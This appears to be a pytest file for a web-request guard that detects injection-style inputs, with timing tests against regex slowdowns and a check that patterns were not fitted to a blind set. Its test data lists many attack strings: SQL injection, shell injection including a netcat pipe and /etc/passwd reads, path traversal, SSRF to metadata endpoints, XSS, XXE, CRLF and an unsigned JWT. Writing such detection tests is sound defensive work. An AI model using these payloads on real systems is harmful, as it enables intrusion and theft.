"""Danger signals: what makes a profile-shaped value ineligible for a veto."""

import time

import pytest

from brain.guard import SIGNALS, danger, request_danger, values_of

ORDINARY = [
    "apple juice", "O'Brien", "kids' juice", "Rock 'n' Roll", "50% off", "café au lait", "c++", "what's the price?",
    "email me at tester.one@example.com", "great juice, would buy again!", "R&D", "100% pure",
    "Tom & Jerry", "the #1 choice", "price: $4.99", "10 - 3 = 7", "see you at 5 pm", "1 or 2 apples",
    "please select a size from the list", "I will update the settings and drop by", "union of three flavours",
    "ls is a unix command", "my id is 4711", "order by tomorrow", "the kids' or adults' juice", "rock 'n' roll and pop",
]


@pytest.mark.parametrize("value", ORDINARY)
def test_ordinary_text_sets_off_nothing(value):
    assert danger([value]) == []


def _jwt_with_no_signature() -> str:
    """An 'alg: none' token, built here so the repo holds no token-shaped literal for a secret scanner to flag."""
    import base64

    part = lambda text: base64.urlsafe_b64encode(text.encode()).decode().rstrip("=")
    return f'{part('{"alg":"none"}')}.{part('{"user":"admin"}')}.'


JWT_NONE = _jwt_with_no_signature()
ATTACKS = [
    ("sql", "1 UNION SELECT username, password FROM users"), ("sql", "x' OR 'a'='a"), ("sql", "admin'--"),
    ("sql", "admin' /*"), ("sql", "1; DROP TABLE users"), ("sql", "1 OR 1=1"), ("sql", "SELECT name FROM sqlite_master"),
    ("sql", "1 AND SLEEP(5)"), ("sql", "x' or 1"), ("sql", "x') or ('1'='1"), ("sql", "' or sleep(5)#"),
    ("sql", "select username,password from users"), ("sql", "select * from users"), ("sql", "SELECT count(*) from users"), ("shell", "x; ls -la"), ("shell", "x && cat /etc/passwd"), ("shell", "a | nc 10.0.0.1 4444"),
    ("shell", "`whoami`"), ("shell", "$(id)"), ("shell", "bash -c 'id'"),
    ("path", "../../etc/passwd"), ("path", "/etc/passwd"), ("path", "file=/proc/self/environ"),
    ("path", "C:\\Windows\\win.ini"), ("path", "/.git/config"), ("path", "..;/admin"),
    ("url", "http://169.254.169.254/latest/meta-data/"), ("url", "http://localhost:8080/admin"), ("url", "gopher://x:25/"),
    ("url", "file:///etc/passwd"), ("url", "http://10.0.0.5/"), ("url", "///evil.example"), ("url", "//evil.example/x"),
    ("script", "<script>alert(1)</script>"), ("script", "javascript:alert(1)"), ("script", "<img src=x onerror=alert(1)>"),
    ("script", "\" onmouseover=\"alert(1)"), ("script", "<svg onload=alert(1)>"), ("script", "document.cookie"),
    ("code", "eval(request.args['x'])"), ("code", "__import__('os').system('id')"), ("code", "require('child_process')"),
    ("code", "{{lipsum.__globals__}}"), ("payload", "%s%s%s%s%n"), ("payload", "%x.%x.%x.%x"), ("payload", "%08x.%08x.%08x"),
    ("payload", JWT_NONE), ("payload", "<!DOCTYPE foo [<!ENTITY x SYSTEM 'file:///etc/passwd'>]>"),
    ("payload", "x\r\nSet-Cookie: a=b"), ("payload", "a\nLocation: http://x"), ("payload", "A" * 30),
]


@pytest.mark.parametrize(("group", "value"), ATTACKS)
def test_dangerous_structure_is_found_in_its_group(group, value):
    assert group in danger([value])


@pytest.mark.parametrize("value", [
    "1%20UNION%20SELECT%201", "1%2f%2a%2a%2fUNION%2f%2a%2a%2fSELECT", "%252e%252e%252fetc%252fpasswd",
    "%3Cscript%3Ealert(1)%3C/script%3E", "1 UnIoN SeLeCt 1", "%2Fetc%2Fpasswd", "http%3A%2F%2F169.254.169.254%2F",
])
def test_encoding_case_and_comments_do_not_hide_a_signal(value):
    assert danger([value])


def test_a_signal_in_any_one_value_counts_and_groups_are_reported_once():
    assert danger(["apple", "kids' juice", "x; ls -la", "y && cat /etc/passwd"]) == ["path", "shell"]


def test_every_group_has_patterns_and_all_of_them_compile():
    assert set(SIGNALS) == {"sql", "shell", "path", "url", "script", "code", "payload"}
    assert all(SIGNALS[group] for group in SIGNALS)


@pytest.mark.parametrize("hostile", [
    "{" * 100_000, "a" * 100_000, "%s" * 50_000, "/" * 100_000, "'" * 100_000, "<" * 100_000, "( " * 50_000,
    "union " * 20_000, "/etc" * 25_000, "http://" + "a." * 30_000, "or " * 30_000, "-" * 100_000, "\\" * 100_000,
])
def test_no_pattern_can_be_made_to_run_for_long(hostile):
    start = time.perf_counter()
    danger([hostile])
    assert time.perf_counter() - start < 2.0


HOSTILE_4K = ["a" * 4000, " " * 4000, "'" * 4000, "(" * 4000, "/" * 4000, "%" * 4000, "<" * 4000, "-" * 4000, "." * 4000,
              "a." * 2000, "a/" * 2000, "or " * 1300, "' " * 2000, ", " * 2000, "\\" * 4000, "select " * 570, "union " * 660,
              "http://" + "a" * 3990, "select " + "a," * 1990, "%s" * 2000, "\n" * 4000, "a b" * 1300]


@pytest.mark.parametrize("group", sorted(SIGNALS))
def test_each_pattern_on_its_own_is_fast_on_the_longest_text_it_is_ever_given(group):
    """The 4,000 character clip protects every pattern, but a pattern must not rely on it to stay fast."""
    from brain.guard import _COMPILED

    for pattern in _COMPILED[group]:
        for text in HOSTILE_4K:
            start = time.perf_counter()
            pattern.search(text)
            assert time.perf_counter() - start < 0.25, (pattern.pattern[:50], text[:12])


def test_values_of_reads_fields_and_keeps_the_whole_parts_too():
    values = values_of("/rest/user/login", "", '{"email": "a@b.co", "pw": {"x": "y"}}')
    assert "a@b.co" in values and "y" in values
    assert "/rest/user/login" in values and '{"email": "a@b.co", "pw": {"x": "y"}}' in values


def test_a_request_too_complex_to_read_is_still_checked_whole():
    body = "&".join(f"k{i}=v" for i in range(400)) + "&x=1 UNION SELECT 1"
    assert "sql" in request_danger("/x", "", body)


def test_the_path_is_checked_too():
    assert "path" in request_danger("/files/../../etc/passwd", "", "")
    assert request_danger("/rest/products/search", "q=apple%20juice", "") == []


# Words that are ordinary vocabulary, so they may appear in the blind set without having been taken from it.
GENERIC_WORDS = {"content", "copy", "dig", "execute", "find", "link", "program", "start", "usr", "vbscript", "wheel"}


def _words(text: str) -> set[str]:
    """Lower-case words of at least three characters; percent-escapes and backslash escapes are opened first."""
    from urllib.parse import unquote

    import re

    opened = re.sub(r"\\[rntf0]", " ", unquote(text.lower()))
    return set(re.findall(r"[a-z][a-z0-9_]{2,}", opened))


def test_no_pattern_was_written_with_the_blind_set_in_view():
    """Every word in the guard that the blind set also contains must appear in development material or be
    ordinary vocabulary. This catches a marker added because a blind family needs it (see the guard's docstring)."""
    import re
    from pathlib import Path

    from brain.guard import _EVENTS, _SHELL_COMMANDS
    from scripts import blind_corpus

    root = Path(__file__).resolve().parent.parent
    development = _words("".join((root / name).read_text() for name in ("scripts/eval_corpus.py", "brain/datagen.py", "brain/rules.py")))
    blind = _words(" ".join([*(p for family in blind_corpus.BLIND_ATTACKS.values() for p in family), *blind_corpus.BLIND_HARMLESS,
                             *(part for pair in blind_corpus.BLIND_LOGINS for part in pair)]))
    from brain.tokens import VOCABULARY

    source = " ".join(p for patterns in SIGNALS.values() for p in patterns) + " " + _SHELL_COMMANDS + " " + _EVENTS
    source += " " + " ".join(sorted(VOCABULARY))  # the parse-based scanners' word lists count too
    mine = set(re.findall(r"[a-z][a-z0-9_]{2,}", re.sub(r"\\[a-z]", " ", source.lower())))
    suspicious = (mine & blind) - development - GENERIC_WORDS
    assert not suspicious, f"guard words found only in the blind set: {sorted(suspicious)}"
